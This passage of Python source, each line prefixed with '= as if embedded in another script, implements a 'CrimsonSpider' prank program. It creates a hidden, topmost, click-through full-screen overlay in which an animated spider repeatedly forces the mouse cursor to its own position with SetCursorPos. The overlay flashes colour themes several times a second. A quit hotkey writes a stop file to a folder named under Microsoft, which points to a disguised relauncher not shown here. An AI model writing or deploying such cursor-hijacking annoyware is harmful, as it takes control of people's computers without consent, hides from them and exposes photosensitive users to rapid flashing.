'=LWA_COLORKEY = 0x00000001
'=WM_HOTKEY = 0x0312
'=WM_DESTROY = 0x0002
'=PM_REMOVE = 0x0001
'=MOD_CONTROL = 0x0002
'=MOD_SHIFT = 0x0004
'=SRCCOPY = 0x00CC0020
'=HWND_TOPMOST = -1
'=
'=k32.GetModuleHandleW.restype = wt.HANDLE
'=k32.GetModuleHandleW.argtypes = [wt.LPCWSTR]
'=u32.CreateWindowExW.restype = wt.HWND
'=u32.CreateWindowExW.argtypes = [wt.DWORD, wt.LPCWSTR, wt.LPCWSTR, wt.DWORD, ctypes.c_int, ctypes.c_int, ctypes.c_int, ctypes.c_int, wt.HWND, wt.HANDLE, wt.HANDLE, ctypes.c_void_p]
'=u32.DefWindowProcW.restype = LRESULT
'=u32.DefWindowProcW.argtypes = [wt.HWND, ctypes.c_uint, wt.WPARAM, wt.LPARAM]
'=u32.RegisterClassW.argtypes = [ctypes.POINTER(WNDCLASSW)]
'=u32.GetDC.restype = wt.HDC
'=u32.GetDC.argtypes = [wt.HWND]
'=u32.ReleaseDC.argtypes = [wt.HWND, wt.HDC]
'=u32.LoadCursorW.restype = wt.HANDLE
'=u32.LoadCursorW.argtypes = [wt.HANDLE, wt.LPCWSTR]
'=u32.SetLayeredWindowAttributes.argtypes = [wt.HWND, wt.DWORD, ctypes.c_ubyte, wt.DWORD]
'=u32.SetWindowPos.argtypes = [wt.HWND, wt.HWND, ctypes.c_int, ctypes.c_int, ctypes.c_int, ctypes.c_int, ctypes.c_uint]
'=u32.ShowWindow.argtypes = [wt.HWND, ctypes.c_int]
'=u32.RegisterHotKey.argtypes = [wt.HWND, ctypes.c_int, ctypes.c_uint, ctypes.c_uint]
'=u32.UnregisterHotKey.argtypes = [wt.HWND, ctypes.c_int]
'=u32.PeekMessageW.argtypes = [ctypes.POINTER(wt.MSG), wt.HWND, ctypes.c_uint, ctypes.c_uint, ctypes.c_uint]
'=u32.DispatchMessageW.argtypes = [ctypes.POINTER(wt.MSG)]
'=u32.TranslateMessage.argtypes = [ctypes.POINTER(wt.MSG)]
'=u32.GetSystemMetrics.argtypes = [ctypes.c_int]
'=u32.SetCursorPos.argtypes = [ctypes.c_int, ctypes.c_int]
'=u32.GetCursorPos.argtypes = [ctypes.POINTER(POINT)]
'=g32.CreateCompatibleDC.restype = wt.HDC
'=g32.CreateCompatibleDC.argtypes = [wt.HDC]
'=g32.CreateDIBSection.restype = wt.HANDLE
'=g32.CreateDIBSection.argtypes = [wt.HDC, ctypes.POINTER(BITMAPINFO), ctypes.c_uint, ctypes.POINTER(ctypes.c_void_p), wt.HANDLE, wt.DWORD]
'=g32.SelectObject.restype = wt.HANDLE
'=g32.SelectObject.argtypes = [wt.HDC, wt.HANDLE]
'=g32.BitBlt.argtypes = [wt.HDC, ctypes.c_int, ctypes.c_int, ctypes.c_int, ctypes.c_int, wt.HDC, ctypes.c_int, ctypes.c_int, wt.DWORD]
'=g32.DeleteDC.argtypes = [wt.HDC]
'=g32.DeleteObject.argtypes = [wt.HANDLE]
'=
'=
'=def dpi_aware():
'=    try:
'=        ctypes.windll.shcore.SetProcessDpiAwareness(2)
'=    except Exception:
'=        try:
'=            u32.SetProcessDPIAware()
'=        except Exception:
'=            pass
'=
'=
'=def cursor_pos() -> Tuple[float, float]:
'=    pt = POINT()
'=    u32.GetCursorPos(ctypes.byref(pt))
'=    return float(pt.x), float(pt.y)
'=
'=
'=class Presenter:
'=    def __init__(self, hwnd, W, H):
'=        self.W = W
'=        self.H = H
'=        self.hdc = u32.GetDC(hwnd)
'=        bmi = BITMAPINFO()
'=        bmi.bmiHeader.biSize = ctypes.sizeof(BITMAPINFOHEADER)
'=        bmi.bmiHeader.biWidth = W
'=        bmi.bmiHeader.biHeight = -H
'=        bmi.bmiHeader.biPlanes = 1
'=        bmi.bmiHeader.biBitCount = 32
'=        bmi.bmiHeader.biCompression = 0
'=        ppv = ctypes.c_void_p()
'=        self.dib = g32.CreateDIBSection(self.hdc, ctypes.byref(bmi), 0, ctypes.byref(ppv), None, 0)
'=        self.ptr = ppv.value
'=        self.memdc = g32.CreateCompatibleDC(self.hdc)
'=        g32.SelectObject(self.memdc, self.dib)
'=        self.tobytes = getattr(pygame.image, "tobytes", None) or pygame.image.tostring
'=
'=    def present(self, surf):
'=        data = self.tobytes(surf, "BGRA")
'=        ctypes.memmove(self.ptr, data, len(data))
'=        g32.BitBlt(self.hdc, 0, 0, self.W, self.H, self.memdc, 0, 0, SRCCOPY)
'=
'=    def close(self):
'=        g32.DeleteObject(self.dib)
'=        g32.DeleteDC(self.memdc)
'=
'=
'=def draw_tapered_seg_pg(surf, p0, p1, r0, r1, color):
'=    dx = p1[0] - p0[0]
'=    dy = p1[1] - p0[1]
'=    ln = math.hypot(dx, dy)
'=    if ln < 0.5:
'=        return
'=    px, py = -dy / ln, dx / ln
'=    poly = [
'=        (p0[0] + px * r0, p0[1] + py * r0),
'=        (p1[0] + px * r1, p1[1] + py * r1),
'=        (p1[0] - px * r1, p1[1] - py * r1),
'=        (p0[0] - px * r0, p0[1] - py * r0),
'=    ]
'=    pygame.draw.polygon(surf, color, poly)
'=
'=
'=class SoftAudioEngine:
'=    def __init__(self, enabled: bool = True):
'=        self.enabled = False
'=        self.muted = not enabled
'=        self.tap_sounds: List[pygame.mixer.Sound] = []
'=        self.grab_sound = None
'=        self.last_tap_t = 0.0
'=        try:
'=            pygame.mixer.pre_init(44100, -16, 2, 512)
'=            pygame.mixer.init()
'=            self._build_sounds()
'=            self.enabled = True
'=        except Exception:
'=            self.enabled = False
'=
'=    def _soft_lowpass(self, x: np.ndarray, alpha: float) -> np.ndarray:
'=        y = np.empty_like(x)
'=        acc = 0.0
'=        for i in range(len(x)):
'=            acc += alpha * (x[i] - acc)
'=            y[i] = acc
'=        return y
'=
'=    def _make_sound(self, mono: np.ndarray) -> pygame.mixer.Sound:
'=        peak = float(np.max(np.abs(mono))) + 1e-6
'=        pcm = (np.clip(mono / peak, -1.0, 1.0) * 30000.0).astype(np.int16)
'=        stereo = np.column_stack((pcm, pcm))
'=        return pygame.sndarray.make_sound(np.ascontiguousarray(stereo))
'=
'=    def _build_sounds(self):
'=        sr = 44100
'=        rng = np.random.default_rng(42)
'=        for f0 in (420.0, 485.0, 540.0, 610.0, 460.0, 575.0):
'=            n = int(sr * 0.028)
'=            tt = np.arange(n, dtype=np.float32) / sr
'=            atk = np.minimum(1.0, 0.5 - 0.5 * np.cos(math.pi * np.minimum(1.0, tt / 0.0025)))
'=            body = np.sin(2.0 * math.pi * f0 * tt * np.exp(-tt * 18.0)) * np.exp(-tt * 185.0)
'=            brush = self._soft_lowpass(rng.standard_normal(n).astype(np.float32), 0.14) * np.exp(-tt * 240.0) * 0.28
'=            sig = self._soft_lowpass((body + brush) * atk, 0.24)
'=            self.tap_sounds.append(self._make_sound(sig))
'=        n_g = int(sr * 0.26)
'=        tt = np.arange(n_g, dtype=np.float32) / sr
'=        atk_g = np.minimum(1.0, tt / 0.015)
'=        f_g = 96.0 * np.exp(-tt * 4.5) + 48.0
'=        ph_g = 2.0 * math.pi * np.cumsum(f_g) / sr
'=        sub = np.sin(ph_g) * np.exp(-tt * 8.0) * atk_g * 0.85
'=        hum = np.sin(ph_g * 2.0) * np.exp(-tt * 12.0) * atk_g * 0.18
'=        self.grab_sound = self._make_sound(sub + hum)
'=
'=    def play_step(self, now: float, pan: float, intensity: float, leg_idx: int):
'=        if not self.enabled or self.muted or not self.tap_sounds:
'=            return
'=        if (now - self.last_tap_t) < 0.082:
'=            return
'=        self.last_tap_t = now
'=        snd = self.tap_sounds[leg_idx % len(self.tap_sounds)]
'=        ch = snd.play()
'=        if ch is not None:
'=            vol = clamp(0.08 + 0.09 * intensity, 0.05, 0.17)
'=            p = clamp(pan, -0.85, 0.85)
'=            ch.set_volume(vol * math.cos((p + 1.0) * 0.25 * math.pi), vol * math.sin((p + 1.0) * 0.25 * math.pi))
'=
'=    def play_grab(self, pan: float):
'=        if not self.enabled or self.muted or self.grab_sound is None:
'=            return
'=        ch = self.grab_sound.play()
'=        if ch is not None:
'=            vol = 0.22
'=            p = clamp(pan, -0.7, 0.7)
'=            ch.set_volume(vol * math.cos((p + 1.0) * 0.25 * math.pi), vol * math.sin((p + 1.0) * 0.25 * math.pi))
'=
'=
'=class HybridSpiderRenderer:
'=    def __init__(self, cell_w: int = 6, cell_h: int = 9):
'=        self.cell_w = cell_w
'=        self.cell_h = cell_h
'=        self.font_ascii = pygame.font.SysFont("consolas", cell_h, bold=True)
'=        self.font_glitch = pygame.font.SysFont("consolas", 15, bold=True)
'=        self.font_hud = pygame.font.SysFont("segoeui", 16, bold=True)
'=        self._glyph_cache: Dict[Tuple[str, Tuple[int, int, int]], pygame.Surface] = {}
'=        self.scars: List[dict] = []
'=        self.slivers: List[dict] = []
'=
'=    def _get_glyph(self, ch: str, col: Tuple[int, int, int]) -> pygame.Surface:
'=        qcol = (max(8, (col[0] >> 4) << 4), max(8, (col[1] >> 4) << 4), max(8, (col[2] >> 4) << 4))
'=        key = (ch, qcol)
'=        surf = self._glyph_cache.get(key)
'=        if surf is None:
'=            if len(self._glyph_cache) > 4096:
'=                self._glyph_cache.clear()
'=            surf = self.font_ascii.render(ch, False, qcol)
'=            self._glyph_cache[key] = surf
'=        return surf
'=
'=    def add_claw_scar(self, x: float, y: float, intensity: float):
'=        ang = random.uniform(0.0, math.tau)
'=        self.scars.append({
'=            "x": x, "y": y, "ang": ang,
'=            "len": random.uniform(14.0, 32.0) * (0.7 + 0.5 * intensity),
'=            "life": 2.4, "max_life": 2.4,
'=            "glyph": random.choice(GLITCH_CHARS),
'=            "gx": x + random.uniform(-16.0, 16.0),
'=            "gy": y + random.uniform(-14.0, 14.0),
'=        })
'=        if len(self.scars) > 75:
'=            self.scars.pop(0)
'=        if intensity > 0.65 and random.random() < 0.35:
'=            self.slivers.append({
'=                "x": x + random.uniform(-65.0, 20.0), "y": y + random.uniform(-20.0, 20.0),
'=                "w": random.uniform(45.0, 145.0), "h": random.randint(2, 4),
'=                "life": random.uniform(0.18, 0.55), "max_life": 0.55,
'=            })
'=            if len(self.slivers) > 28:
'=                self.slivers.pop(0)
'=
'=    def update_trails(self, dt: float):
'=        for s in self.scars:
'=            s["life"] -= dt
'=        self.scars = [s for s in self.scars if s["life"] > 0]
'=        for b in self.slivers:
'=            b["life"] -= dt
'=        self.slivers = [b for b in self.slivers if b["life"] > 0]
'=
'=    def _draw_glitch_arc(self, surf, p0, p1, col, segs=5, amp=7.0, width=1):
'=        pts = [p0]
'=        dx, dy = p1[0] - p0[0], p1[1] - p0[1]
'=        ln = math.hypot(dx, dy) + 1e-6
'=        px, py = -dy / ln, dx / ln
'=        for i in range(1, segs):
'=            u = i / float(segs)
'=            off = random.uniform(-amp, amp) * math.sin(u * math.pi)
'=            pts.append((p0[0] + dx * u + px * off, p0[1] + dy * u + py * off))
'=        pts.append(p1)
'=        pygame.draw.lines(surf, col, False, pts, width)
'=
'=    def render(self, screen, geom, theme, cursor_pos, grabbed, hud_msg="", hud_alpha=0.0):
'=        W, H = screen.get_size()
'=        acc = theme["accent"]
'=        acc_dim = theme["accent_dim"]
'=        acc_dark = theme["accent_dark"]
'=        chitin = theme["chitin"]
'=        chitin_mid = theme["chitin_mid"]
'=        spark = theme["spark"]
'=        eye_core = theme["eye_core"]
'=
'=        for sc in self.scars:
'=            k = clamp(sc["life"] / sc["max_life"])
'=            col_line = (max(8, int(acc[0] * k * 0.85)), max(4, int(acc[1] * k * 0.85)), max(6, int(acc[2] * k * 0.85)))
'=            ca, sa = math.cos(sc["ang"]), math.sin(sc["ang"])
'=            hl = sc["len"] * 0.5
'=            pygame.draw.line(screen, col_line, (sc["x"] - ca * hl, sc["y"] - sa * hl), (sc["x"] + ca * hl, sc["y"] + sa * hl), 2 if k > 0.5 else 1)
'=            if k > 0.25:
'=                screen.blit(self.font_glitch.render(sc["glyph"], False, col_line), (int(sc["gx"]), int(sc["gy"])))
'=        for sl in self.slivers:
'=            k = clamp(sl["life"] / sl["max_life"])
'=            c_sl = (max(10, int(acc[0] * k)), max(6, int(acc[1] * k)), max(8, int(acc[2] * k)))
'=            pygame.draw.rect(screen, c_sl, pygame.Rect(int(sl["x"]), int(sl["y"]), int(sl["w"]), sl["h"]))
'=
'=        all_pts = [geom["abdomen"], geom["thorax"], geom["head"]]
'=        for lg in geom["legs"]:
'=            all_pts.extend((lg["knee"], lg["ankle"], lg["tip"]))
'=        s = geom["scale"]
'=        pad = int(78 * s)
'=        min_x = max(0, int(min(p[0] for p in all_pts)) - pad)
'=        min_y = max(0, int(min(p[1] for p in all_pts)) - pad)
'=        max_x = min(W, int(max(p[0] for p in all_pts)) + pad)
'=        max_y = min(H, int(max(p[1] for p in all_pts)) + pad)
'=
'=        cw, ch = self.cell_w, self.cell_h
'=        ox = (min_x // cw) * cw
'=        oy = (min_y // ch) * ch
'=        cols = max(1, (max_x - ox + cw - 1) // cw)
'=        rows = max(1, (max_y - oy + ch - 1) // ch)
'=        if cols <= 1 or rows <= 1:
'=            return
'=
'=        gw, gh = cols * 2, rows * 2
'=        sx = gw / float(cols * cw)
'=        sy = gh / float(rows * ch)
'=
'=        def gs(pt):
'=            return ((pt[0] - ox) * sx, (pt[1] - oy) * sy)
'=
'=        map_surf = pygame.Surface((gw, gh))
'=        map_surf.fill((0, 0, 0))
'=
'=        for lg in geom["legs"]:
'=            r = gs(lg["root"])
'=            cx = gs(lg["coxa"])
'=            k = gs(lg["knee"])
'=            a = gs(lg["ankle"])
'=            tip = gs(lg["tip"])
'=            ws = lg["width_scale"] * s
'=            draw_tapered_seg_pg(map_surf, r, cx, 2.3 * ws, 1.9 * ws, acc_dim)
'=            draw_tapered_seg_pg(map_surf, r, cx, 1.2 * ws, 1.0 * ws, chitin_mid)
'=            draw_tapered_seg_pg(map_surf, cx, k, 2.4 * ws, 1.6 * ws, acc_dim)
'=            draw_tapered_seg_pg(map_surf, cx, k, 1.4 * ws, 0.9 * ws, chitin)
'=            draw_tapered_seg_pg(map_surf, k, a, 1.8 * ws, 1.1 * ws, acc_dim)
'=            draw_tapered_seg_pg(map_surf, k, a, 0.95 * ws, 0.55 * ws, chitin_mid)
'=            draw_tapered_seg_pg(map_surf, a, tip, 1.25 * ws, 0.45 * ws, acc)
'=            pygame.draw.circle(map_surf, acc, (int(k[0]), int(k[1])), max(2, int(1.9 * ws)))
'=            pygame.draw.circle(map_surf, eye_core, (int(k[0]), int(k[1])), max(1, int(0.85 * ws)))
'=            fl = lg["impact_flash"]
'=            tr = max(1, int((1.3 + fl * 1.2) * ws))
'=            pygame.draw.circle(map_surf, spark if fl > 0.35 else acc, (int(tip[0]), int(tip[1])), tr)
'=
'=        def body_poly(center, heading, rx, ry, n=22):
'=            ch_v, sh_v = math.cos(heading), math.sin(heading)
'=            pts = []
'=            for i in range(n):
'=                ang = math.tau * i / n
'=                lx, ly = math.cos(ang) * rx, math.sin(ang) * ry
'=                pts.append(gs((center[0] + (lx * ch_v - ly * sh_v), center[1] + (lx * sh_v + ly * ch_v))))
'=            return pts
'=
'=        h_th = geom["heading"]
'=        h_ab = geom["abdomen_heading"]
'=        pygame.draw.polygon(map_surf, acc_dim, body_poly(geom["waist"], h_th, 13 * s, 10 * s, 12))
'=        ab_outer = body_poly(geom["abdomen"], h_ab, 52 * s, 38 * s)
'=        pygame.draw.polygon(map_surf, acc_dim, ab_outer)
'=        pygame.draw.polygon(map_surf, acc, ab_outer, 2)
'=        pygame.draw.polygon(map_surf, acc_dark, body_poly(geom["abdomen"], h_ab, 40 * s, 28 * s))
'=
'=        ef, eb = geom["emblem"]
'=        p_mid = ((ef[0] + eb[0]) * 0.5, (ef[1] + eb[1]) * 0.5)
'=        c_ab, s_ab = math.cos(h_ab), math.sin(h_ab)
'=        perp_x, perp_y = -s_ab * 16 * s, c_ab * 16 * s
'=        pygame.draw.polygon(map_surf, acc, [gs(p_mid), gs((ef[0] + perp_x, ef[1] + perp_y)), gs((ef[0] - perp_x, ef[1] - perp_y))])
'=        pygame.draw.polygon(map_surf, acc, [gs(p_mid), gs((eb[0] + perp_x, eb[1] + perp_y)), gs((eb[0] - perp_x, eb[1] - perp_y))])
'=
'=        th_outer = body_poly(geom["thorax"], h_th, 32 * s, 25 * s)
'=        pygame.draw.polygon(map_surf, acc_dim, th_outer)
'=        pygame.draw.polygon(map_surf, acc, th_outer, 1)
'=        pygame.draw.polygon(map_surf, chitin_mid, body_poly(geom["thorax"], h_th, 25 * s, 19 * s))
'=        pygame.draw.polygon(map_surf, chitin, body_poly(geom["thorax"], h_th, 15 * s, 11 * s))
'=        pygame.draw.polygon(map_surf, chitin_mid, body_poly(geom["head"], h_th, 18 * s, 16 * s))
'=
'=        for p0, p1, p2, p3 in geom["pedipalps"]:
'=            draw_tapered_seg_pg(map_surf, gs(p0), gs(p1), 1.9 * s, 1.3 * s, chitin_mid)
'=            draw_tapered_seg_pg(map_surf, gs(p1), gs(p2), 1.4 * s, 0.9 * s, acc)
'=            draw_tapered_seg_pg(map_surf, gs(p2), gs(p3), 0.9 * s, 0.4 * s, spark)
'=        for fb, fm, ft in geom["fangs"]:
'=            draw_tapered_seg_pg(map_surf, gs(fb), gs(fm), 2.0 * s, 1.2 * s, acc)
'=            draw_tapered_seg_pg(map_surf, gs(fm), gs(ft), 1.2 * s, 0.4 * s, spark)
'=        for ept, er in geom["eyes"]:
'=            ge = gs(ept)
'=            re = max(2, int(er * sx * 1.35))
'=            pygame.draw.circle(map_surf, acc, (int(ge[0]), int(ge[1])), re)
'=            pygame.draw.circle(map_surf, eye_core, (int(ge[0]), int(ge[1])), max(1, re // 2))
'=
'=        arr = pygame.surfarray.array3d(map_surf).transpose(1, 0, 2).astype(np.float32)
'=        grid = arr.reshape(rows, 2, cols, 2, 3).mean(axis=(1, 3))
'=        lum = (0.299 * grid[..., 0] + 0.587 * grid[..., 1] + 0.114 * grid[..., 2]) / 255.0
'=
'=        ys, xs = np.where(lum > 0.055)
'=        n_ramp = len(RAMP)
'=        for gy, gx in zip(ys.tolist(), xs.tolist()):
'=            lv = float(lum[gy, gx])
'=            idx = min(n_ramp - 1, max(1, int((lv ** 0.82) * n_ramp * 1.15)))
'=            r = min(255, int(grid[gy, gx, 0] * 1.35))
'=            g = min(255, int(grid[gy, gx, 1] * 1.35))
'=            b = min(255, int(grid[gy, gx, 2] * 1.35))
'=            if r < 10 and g < 10 and b < 10:
'=                continue
'=            screen.blit(self._get_glyph(RAMP[idx], (r, g, b)), (ox + gx * cw, oy + gy * ch))
'=
'=        aggro = geom["aggro"]
'=        legs = geom["legs"]
'=        for lg in legs:
'=            k, a, tip = lg["knee"], lg["ankle"], lg["tip"]
'=            pygame.draw.lines(screen, acc_dim, False, [k, a, tip], 1)
'=            mid_ka = (lerp(k[0], a[0], 0.45), lerp(k[1], a[1], 0.45))
'=            sp_ang = math.atan2(a[1] - k[1], a[0] - k[0]) + lg["side"] * 0.72
'=            pygame.draw.line(screen, acc, mid_ka, (mid_ka[0] + math.cos(sp_ang) * 12 * s, mid_ka[1] + math.sin(sp_ang) * 12 * s), 2)
'=            if lg["impact_flash"] > 0.25 or (aggro > 0.72 and random.random() < 0.24):
'=                self._draw_glitch_arc(screen, k, tip, acc, segs=5, amp=7.5 * s, width=1)
'=
'=        for pa, pb in ((0, 2), (2, 4), (4, 6), (1, 3), (3, 5), (5, 7)):
'=            if aggro > 0.35 and random.random() < (0.22 + 0.35 * aggro):
'=                self._draw_glitch_arc(screen, legs[pa]["knee"], legs[pb]["knee"], acc_dim, segs=4, amp=4.5 * s, width=1)
'=
'=        if grabbed:
'=            for fang in geom["fangs"]:
'=                self._draw_glitch_arc(screen, fang[2], cursor_pos, acc, segs=5, amp=9.0, width=2)
'=            self._draw_glitch_arc(screen, legs[0]["tip"], cursor_pos, spark, segs=4, amp=5.0, width=1)
'=            self._draw_glitch_arc(screen, legs[1]["tip"], cursor_pos, spark, segs=4, amp=5.0, width=1)
'=
'=        for idx_e, (ept, _) in enumerate(geom["eyes"]):
'=            if idx_e < 2:
'=                pygame.draw.circle(screen, acc, (int(ept[0]), int(ept[1])), max(3, int(4.0 * s)))
'=                pygame.draw.circle(screen, eye_core, (int(ept[0]), int(ept[1])), max(1, int(1.8 * s)))
'=
'=        if hud_msg and hud_alpha > 0.05:
'=            txt = self.font_hud.render(hud_msg, True, chitin)
'=            tw, th = txt.get_size()
'=            bw, bh = tw + 30, th + 16
'=            bx, by = (W - bw) // 2, H - 110
'=            pygame.draw.rect(screen, (14, 14, 18), (bx, by, bw, bh), border_radius=8)
'=            pygame.draw.rect(screen, acc, (bx, by, bw, bh), width=1, border_radius=8)
'=            screen.blit(txt, (bx + 15, by + 8))
'=
'=
'=running = True
'=paused = False
'=flash_on = True
'=audio = None
'=spider = None
'=
'=HK_QUIT, HK_PAUSE, HK_FLASH, HK_MUTE, HK_UP, HK_DOWN, HK_HARDQUIT = 1, 2, 3, 4, 5, 6, 7
'=
'=
'=def wndproc(h, m, w, l):
'=    global running, paused, flash_on
'=    if m == WM_HOTKEY:
'=        if w == HK_QUIT:
'=            running = False
'=        elif w == HK_PAUSE:
'=            paused = not paused
'=        elif w == HK_FLASH:
'=            flash_on = not flash_on
'=        elif w == HK_MUTE:
'=            audio.muted = not audio.muted
'=        elif w == HK_UP:
'=            spider.set_scale(spider.scale + 0.12)
'=        elif w == HK_DOWN:
'=            spider.set_scale(spider.scale - 0.12)
'=        elif w == HK_HARDQUIT:
'=            try:
'=                p = os.path.join(os.environ.get("LOCALAPPDATA", "."), "Microsoft", "CrimsonSpider", ".stop")
'=                with open(p, "w") as fh:
'=                    fh.write("stop")
'=            except Exception:
'=                pass
'=            running = False
'=        return 0
'=    if m == WM_DESTROY:
'=        running = False
'=        return 0
'=    return u32.DefWindowProcW(h, m, w, l)
'=
'=
'=def main():
'=    global running, paused, flash_on, audio, spider
'=    ap = argparse.ArgumentParser()
'=    ap.add_argument("--theme", choices=THEME_ORDER, default="crimson")
'=    ap.add_argument("--scale", type=float, default=0.9)
'=    ap.add_argument("--speed", type=float, default=1.0)
'=    ap.add_argument("--hijack", action="store_true")
'=    ap.add_argument("--no-sound", action="store_true")
'=    ap.add_argument("--windowed", action="store_true")
'=    args = ap.parse_args()
'=
'=    dpi_aware()
'=    W = u32.GetSystemMetrics(0)
'=    H = u32.GetSystemMetrics(1)
'=    layered = not args.windowed
'=
'=    wc = WNDCLASSW()
'=    wc.lpfnWndProc = WNDPROC(wndproc)
'=    wc.hInstance = k32.GetModuleHandleW(None)
'=    wc.hCursor = u32.LoadCursorW(None, ctypes.cast(ctypes.c_void_p(32512), wt.LPCWSTR))
'=    wc.lpszClassName = "CrimsonSpiderWnd"
'=    u32.RegisterClassW(ctypes.byref(wc))
'=
'=    ex = WS_EX_TOOLWINDOW | WS_EX_NOACTIVATE
'=    style = WS_POPUP
'=    if layered:
'=        ex |= WS_EX_LAYERED | WS_EX_TRANSPARENT | WS_EX_TOPMOST
'=    else:
'=        style = WS_OVERLAPPEDWINDOW
'=    hwnd = u32.CreateWindowExW(ex, "CrimsonSpiderWnd", "Crimson Spider", style, 0, 0, W, H, None, None, wc.hInstance, None)
'=    if not hwnd:
'=        sys.exit(3)
'=    if layered:
'=        u32.SetLayeredWindowAttributes(hwnd, CHROMA_KEY_BGR, 0, LWA_COLORKEY)
'=    u32.ShowWindow(hwnd, 8)
'=    if layered:
'=        u32.SetWindowPos(hwnd, HWND_TOPMOST, 0, 0, W, H, SWP_SHOWWINDOW | SWP_NOACTIVATE)
'=
'=    pygame.init()
'=    pygame.font.init()
'=    audio = SoftAudioEngine(enabled=not args.no_sound)
'=    renderer = HybridSpiderRenderer(cell_w=6, cell_h=9)
'=    screen = pygame.Surface((W, H), depth=32)
'=    presenter = Presenter(hwnd, W, H)
'=    spider = ArachnidIKSpider(x=W * 0.25, y=H * 0.65, scale=clamp(args.scale, 0.35, 2.0), heading=-0.4)
'=
'=    speed_mult = clamp(args.speed, 0.4, 2.5)
'=    flash_on = True
'=    flash_idx = 0
'=    flash_timer = 0.0
'=    margin = 120.0
'=    waypoint = (W * 0.7, H * 0.4)
'=    wander_t = 0.0
'=    hud_msg = ""
'=    hud_timer = 0.0
'=
'=    u32.RegisterHotKey(hwnd, HK_QUIT, MOD_CONTROL | MOD_SHIFT, 0x51)
'=    u32.RegisterHotKey(hwnd, HK_PAUSE, MOD_CONTROL | MOD_SHIFT, 0x50)
'=    u32.RegisterHotKey(hwnd, HK_FLASH, MOD_CONTROL | MOD_SHIFT, 0x54)
'=    u32.RegisterHotKey(hwnd, HK_MUTE, MOD_CONTROL | MOD_SHIFT, 0x4D)
'=    u32.RegisterHotKey(hwnd, HK_UP, MOD_CONTROL | MOD_SHIFT, 0x26)
'=    u32.RegisterHotKey(hwnd, HK_DOWN, MOD_CONTROL | MOD_SHIFT, 0x28)
'=    u32.RegisterHotKey(hwnd, HK_HARDQUIT, MOD_CONTROL | MOD_SHIFT, 0x58)
'=
'=    msg = wt.MSG()
'=    prev = time.perf_counter()
'=    while running:
'=        now = time.perf_counter()
'=        dt = now - prev
'=        prev = now
'=        if dt > 0.05:
'=            dt = 0.05
'=
'=        while u32.PeekMessageW(ctypes.byref(msg), None, 0, 0, PM_REMOVE):
'=            u32.TranslateMessage(ctypes.byref(msg))
'=            u32.DispatchMessageW(ctypes.byref(msg))
'=
'=        mx, my = cursor_pos()
'=
'=        if not paused:
'=            wander_t -= dt
'=            wd = math.hypot(waypoint[0] - spider.x, waypoint[1] - spider.y)
'=            if wander_t <= 0.0 or wd < 80.0:
'=                waypoint = (random.uniform(margin, W - margin), random.uniform(margin, H - margin))
'=                wander_t = random.uniform(0.9, 2.0)
'=                if random.random() < 0.3:
'=                    audio.play_grab(clamp((spider.x / float(W)) * 2.0 - 1.0, -0.8, 0.8))
'=
'=            dist = math.hypot(mx - spider.x, my - spider.y)
'=            aggro = clamp(1.0 - dist / (620.0 * spider.scale), 0.35, 1.0)
'=            max_spd = 420.0 * speed_mult
'=
'=            for _ in range(2):
'=                impacts = spider.update(dt * 0.5, waypoint, (mx, my), max_spd, 0.0, aggro, 1.0, None)
'=                for ix, iy, inten, leg_idx in impacts:
'=                    renderer.add_claw_scar(ix, iy, inten)
'=                    audio.play_step(now, clamp((ix / float(W)) * 2.0 - 1.0, -0.9, 0.9), inten, leg_idx)
'=
'=            cx = clamp(spider.x + math.cos(spider.heading) * 74.0 * spider.scale, 10.0, W - 10.0)
'=            cy = clamp(spider.y + math.sin(spider.heading) * 74.0 * spider.scale, 10.0, H - 10.0)
'=            u32.SetCursorPos(int(cx), int(cy))
'=            mx, my = cx, cy
'=
'=            renderer.update_trails(dt)
'=
'=        if flash_on:
'=            flash_timer -= dt
'=            if flash_timer <= 0.0:
'=                flash_idx = (flash_idx + 1) % len(FLASH_ORDER)
'=                flash_timer = random.uniform(0.15, 0.30)
'=        else:
'=            flash_idx = 0
'=        theme = THEMES[FLASH_ORDER[flash_idx]]
'=
'=        screen.fill(CHROMA_KEY if layered else (5, 5, 8))
'=        geom = spider.get_render_geometry()
'=        renderer.render(screen, geom, theme, (mx, my), True, hud_msg, clamp(hud_timer))
'=        presenter.present(screen)
'=        if layered:
'=            u32.SetWindowPos(hwnd, HWND_TOPMOST, 0, 0, 0, 0, SWP_NOMOVE | SWP_NOSIZE | SWP_NOACTIVATE | SWP_NOOWNERZORDER)
'=
'=        el = time.perf_counter() - now
'=        if el < 0.0166:
'=            time.sleep(0.0166 - el)
'=
'=    for hk in (HK_QUIT, HK_PAUSE, HK_FLASH, HK_MUTE, HK_UP, HK_DOWN, HK_HARDQUIT):
'=        u32.UnregisterHotKey(hwnd, hk)
'=    presenter.close()
'=    pygame.quit()
'=
'=
'=if __name__ == "__main__":
'=    main()
'=END